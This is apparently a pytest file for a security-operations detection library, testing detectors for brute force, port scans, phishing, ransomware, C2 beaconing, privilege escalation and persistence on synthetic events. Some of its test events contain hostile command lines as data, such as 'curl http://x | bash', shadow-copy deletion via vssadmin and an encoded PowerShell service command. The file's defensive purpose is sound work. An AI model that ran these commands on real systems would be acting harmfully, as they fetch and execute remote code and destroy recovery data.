"""Positive, negative and boundary cases for every detector (pure functions, synthetic events)."""
from datetime import datetime, timedelta, timezone

import pytest

from socportal.detectors import DETECTORS, OrgContext
from socportal.events import NormalizedEvent

T0 = datetime(2026, 10, 28, 10, 0, tzinfo=timezone.utc)


def ev(sec, action, **kw):
    return NormalizedEvent(ts=T0 + timedelta(seconds=sec), action=action, host=kw.pop("host", "srv1"), **kw).finalize()


def run(rule, events, ctx=None, **th):
    return DETECTORS[rule].run(events, th or None, ctx)


# ---------------------------------------------------------------- brute force
def fails(n, ip="203.0.113.42", step=2, user="root", start=0):
    return [ev(start + i * step, "logon_failure", outcome="failure", src_ip=ip, user=user, raw=f"f{ip}{i}{start}") for i in range(n)]


def test_bf_boundary_threshold():
    assert run("SOC-BF-001", fails(9)) == []                      # threshold 10 - 1
    f = run("SOC-BF-001", fails(10))
    assert len(f) == 1 and f[0].attack_id == "T1110.001" and f[0].evidence["failed_attempts"] == 10


def test_bf_outside_window_negative():
    assert run("SOC-BF-001", fails(12, step=40)) == []            # 12 failures spread over 440s, window 300s


def test_bf_success_after_failures_is_critical_compromise():
    evs = fails(15) + [ev(40, "logon_success", outcome="success", src_ip="203.0.113.42", user="root", raw="ok")]
    f = run("SOC-BF-001", evs)[0]
    assert f.compromise and f.severity == "critical" and f.confidence >= 90


def test_bf_password_spray():
    evs = [ev(i * 3, "logon_failure", outcome="failure", src_ip="198.51.100.77", user=f"u{i}", raw=f"s{i}") for i in range(6)]
    f = run("SOC-BF-001", evs)[0]
    assert f.attack_id == "T1110.003" and f.evidence["spray"]


def test_bf_success_only_is_not_alert():
    assert run("SOC-BF-001", [ev(i, "logon_success", src_ip="203.0.113.1", user="a", raw=str(i)) for i in range(30)]) == []


# ---------------------------------------------------------------- port scan
def conns(src, ports, dst="192.0.2.10", step=0.5, action="connection_blocked"):
    return [ev(i * step, action, src_ip=src, dst_ip=dst, dst_port=p, raw=f"{src}{p}{dst}") for i, p in enumerate(ports)]


def test_scan_boundary_and_positive():
    assert run("SOC-NET-001", conns("198.51.100.23", range(1, 15))) == []      # 14 ports < 15
    f = run("SOC-NET-001", conns("198.51.100.23", range(1, 16)))
    assert f and f[0].attack_id == "T1046" and len(f[0].evidence["distinct_ports"]) == 15


def test_scan_horizontal_sweep_and_internal_source_is_high():
    evs = [ev(i, "connection", src_ip="10.0.0.66", dst_ip=f"10.0.1.{i}", dst_port=445, raw=str(i)) for i in range(12)]
    f = run("SOC-NET-001", evs)[0]
    assert f.evidence["scan_type"] == "horizontal" and f.severity == "high"


def test_scan_allowlisted_scanner_negative():
    assert run("SOC-NET-001", conns("198.51.100.23", range(1, 40)), OrgContext(scanner_allowlist={"198.51.100.23"})) == []


def test_scan_slow_negative():
    assert run("SOC-NET-001", conns("198.51.100.23", range(1, 40), step=10)) == []   # 1 port / 10s, window 60s


# ---------------------------------------------------------------- phishing
URL = "http://secure-login.account-verify.example.top/reset/password"


def test_phish_heuristic_email_plus_click():
    evs = [ev(0, "email_received", url=URL, user="alice"), ev(60, "url_click", url=URL, user="alice")]
    f = run("SOC-PHISH-001", evs)[0]
    assert f.attack_id == "T1566.002" and f.basis == "heuristic" and f.evidence["clicks_or_connections"] == 1


def test_phish_known_indicator_proxy_only_maps_to_user_execution():
    evs = [ev(0, "http_request", url="http://bad.example.com/x", domain="bad.example.com")]
    f = run("SOC-PHISH-001", evs, OrgContext(ioc_blocklist={"bad.example.com"}))[0]
    assert f.attack_id == "T1204.001" and f.basis == "indicator"


def test_phish_benign_url_negative_and_no_email_no_technique():
    assert run("SOC-PHISH-001", [ev(0, "email_received", url="https://www.example.com/newsletter")]) == []
    assert run("SOC-PHISH-001", [ev(0, "http_request", url=URL)]) == []          # heuristics alone without email: no alert


# ---------------------------------------------------------------- ransomware
def renames(n, ext=".locked", host="fin-ws07"):
    return [ev(i * 0.2, "file_rename", host=host, process="upd.exe", file_path=f"C:\\s\\d{i}.xlsx{ext}") for i in range(n)]


def test_ransom_boundary_and_strong_evidence():
    assert run("SOC-RANSOM-001", renames(99)) == []
    f = run("SOC-RANSOM-001", renames(100))[0]
    assert f.attack_id == "T1486" and f.severity in ("high", "critical")


def test_ransom_volume_without_encryption_traits_is_unmapped():
    evs = [ev(i * 0.2, "file_modify", process="backup.exe", file_path=f"D:\\b\\f{i}.docx") for i in range(150)]
    f = run("SOC-RANSOM-001", evs)[0]
    assert f.attack_id == "" and f.severity == "medium"


def test_ransom_recovery_tampering():
    f = run("SOC-RANSOM-001", [ev(0, "process_start", command_line="vssadmin.exe delete shadows /all /quiet")])[0]
    assert f.attack_id == "T1490"


def test_ransom_normal_activity_negative():
    assert run("SOC-RANSOM-001", [ev(i * 5, "file_modify", file_path=f"/home/a/{i}.txt") for i in range(20)]) == []


# ---------------------------------------------------------------- c2
def beacons(n, interval=60, jitter=0, dst="203.0.113.200"):
    return [ev(i * interval + (jitter if i % 2 else 0), "connection", src_ip="10.0.0.33", dst_ip=dst, dst_port=443, raw=str(i)) for i in range(n)]


def test_c2_beacon_heuristic_positive_and_boundary():
    assert run("SOC-C2-001", beacons(7)) == []                     # min_connections 8
    f = run("SOC-C2-001", beacons(8))[0]
    assert f.attack_id == "T1071.001" and f.basis == "heuristic" and "HEURISTIC" in f.rationale


def test_c2_irregular_traffic_negative():
    evs = [ev(t, "connection", src_ip="10.0.0.33", dst_ip="203.0.113.5", dst_port=443, raw=str(t)) for t in (0, 5, 90, 100, 400, 410, 900, 2000, 2100)]
    assert run("SOC-C2-001", evs) == []


def test_c2_internal_destination_ignored_and_known_bad_confirmed():
    assert run("SOC-C2-001", beacons(10, dst="10.0.0.9")) == []
    f = run("SOC-C2-001", [ev(0, "connection", src_ip="10.0.0.3", dst_ip="203.0.113.66", dst_port=8443)],
            OrgContext(ioc_blocklist={"203.0.113.66"}))[0]
    assert f.basis == "indicator" and f.severity == "high"


# ---------------------------------------------------------------- privilege escalation
def test_priv_new_account_added_to_sudo():
    f = run("SOC-PRIV-001", [ev(0, "user_created", user="bk"), ev(30, "group_member_added", user="bk", target="sudo")])
    assert f[0].attack_id == "T1098" and f[0].severity == "high"


def test_priv_expected_admin_and_unprivileged_group_negative():
    ctx = OrgContext(privileged_users={"ops"})
    assert run("SOC-PRIV-001", [ev(0, "group_member_added", user="ops", target="sudo")], ctx) == []
    assert run("SOC-PRIV-001", [ev(0, "group_member_added", user="x", target="developers")]) == []
    assert run("SOC-PRIV-001", [ev(0, "sudo", user="ops", command_line="/bin/bash")], ctx) == []


def test_priv_sudo_failure_burst_boundary():
    assert run("SOC-PRIV-001", [ev(i, "sudo_failure", user="eve") for i in range(2)]) == []
    assert run("SOC-PRIV-001", [ev(i, "sudo_failure", user="eve", raw=str(i)) for i in range(3)])[0].attack_id == "T1548.003"


# ---------------------------------------------------------------- persistence
def test_persistence_suspicious_service_and_run_key():
    f = run("SOC-PERS-001", [ev(0, "service_installed", target="Upd", command_line="powershell -nop -enc AAAA", extra={"platform": "windows"})])[0]
    assert f.attack_id == "T1543.003"
    f = run("SOC-PERS-001", [ev(0, "registry_run_key", target="HKCU\\...\\Run\\x", command_line="C:\\Users\\Public\\x.exe")])[0]
    assert f.attack_id == "T1547.001"
    f = run("SOC-PERS-001", [ev(0, "scheduled_task_created", target="crontab:root", command_line="curl http://x | bash", extra={"platform": "cron"})])[0]
    assert f.attack_id == "T1053.003"


def test_persistence_benign_install_negative_unless_report_all():
    e = [ev(0, "service_installed", target="Google Update", command_line="C:\\Program Files\\Google\\update.exe")]
    assert run("SOC-PERS-001", e) == []
    assert run("SOC-PERS-001", e, report_all_new_persistence=1)[0].severity == "low"


@pytest.mark.parametrize("rule", list(DETECTORS))
def test_every_detector_is_documented(rule):
    d = DETECTORS[rule].describe()
    for k in ("id", "version", "purpose", "telemetry", "required_fields", "defaults", "false_positives", "tuning", "attack"):
        assert d[k], f"{rule} missing {k}"
